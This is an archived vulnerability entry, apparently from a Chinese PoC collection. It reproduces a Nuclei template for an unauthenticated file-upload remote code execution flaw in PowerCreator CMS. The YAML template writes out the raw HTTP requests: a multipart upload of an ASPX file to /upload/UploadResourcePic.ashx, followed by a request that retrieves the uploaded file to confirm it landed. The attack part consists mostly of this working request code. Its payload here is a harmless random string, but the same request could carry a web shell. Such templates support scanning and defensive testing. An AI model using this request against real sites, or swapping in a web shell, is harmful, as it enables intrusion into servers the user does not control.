---
title: 'powercreator-cms-rce: PowerCreator CMS - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PowerCreator CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/powercreator-cms-rce.yaml
biupoc_url: https://poc.biu.life/ti/qS8llEZLnOHhxNWdeYArMY8BtK4HQoi5rn0X1NdcYwtvw-OLlPy68oX_KAjEQukwUe-L4TsmjuehJHE3QDIRGpueuqzjT8dJHwJA_o_ozg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/powercreator-cms-rce.yaml
- https://s4e.io/tools/powercreator-cms-remote-code-execution
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9ca3b359a4a6d5768ae4c6643fa2863b7a60c3fc+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.0.8
- https://github.com/Elsfa7-110/kenzer-templates
- https://www.ddosi.org/one-fox-v5/
---

# powercreator-cms-rce: PowerCreator CMS - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qS8llEZLnOHhxNWdeYArMY8BtK4HQoi5rn0X1NdcYwtvw-OLlPy68oX_KAjEQukwUe-L4TsmjuehJHE3QDIRGpueuqzjT8dJHwJA_o_ozg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PowerCreator CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PowerCreator CMS is susceptible to a remote code execution vulnerability.

## PoC

```yaml
id: powercreator-cms-rce

info:
  name: PowerCreator CMS - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: |
    PowerCreator CMS is susceptible to a remote code execution vulnerability.
  reference:
    - https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PowerCreatorCms/PowerCreatorCms%E4%BB%BB%E6%84%8F%E4%B8%8A%E4%BC%A0/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: rce,powercreator,intrusive,fileupload,vuln

http:
  - raw:
      - |
        POST /upload/UploadResourcePic.ashx?ResourceID=8382 HTTP/1.1
        Host: {{Hostname}}
        Content-Disposition: form-data;name="file1";filename="poc.aspx";
        Content-Type: multipart/form-data; boundary=---------------------------20873900192357278038549710136

        -----------------------------20873900192357278038549710136
        Content-Disposition: form-data; name="file1"; filename="poc.aspx"
        Content-Type: image/jpeg

        {{randstr}}
        -----------------------------20873900192357278038549710136--
      - |
        GET /ResourcePic/{{endpoint}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: endpoint
        internal: true
        part: body
        regex:
          - "(.*?.ASPX)"
    matchers:
      - type: dsl
        dsl:
          - "contains(body_2, '{{randstr}}') && status_code_2 == 200"
# digest: 4b0a00483046022100edc4158d5a22ea29d0a996c1a70a7ced7b1bca191ca2cdf1eedba01bc0e35a960221009c5dc6b5666097d067ecd9293a6334c09f56c0350d2cc4e7800d50585cbf3c46:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_powercreator-cms-rce-powercreator-cms-remote-code-execution.yaml`](../../pocs/2025/2025_powercreator-cms-rce-powercreator-cms-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/powercreator-cms-rce.yaml
- https://s4e.io/tools/powercreator-cms-remote-code-execution
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9ca3b359a4a6d5768ae4c6643fa2863b7a60c3fc+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.0.8
- https://github.com/Elsfa7-110/kenzer-templates
- https://www.ddosi.org/one-fox-v5/
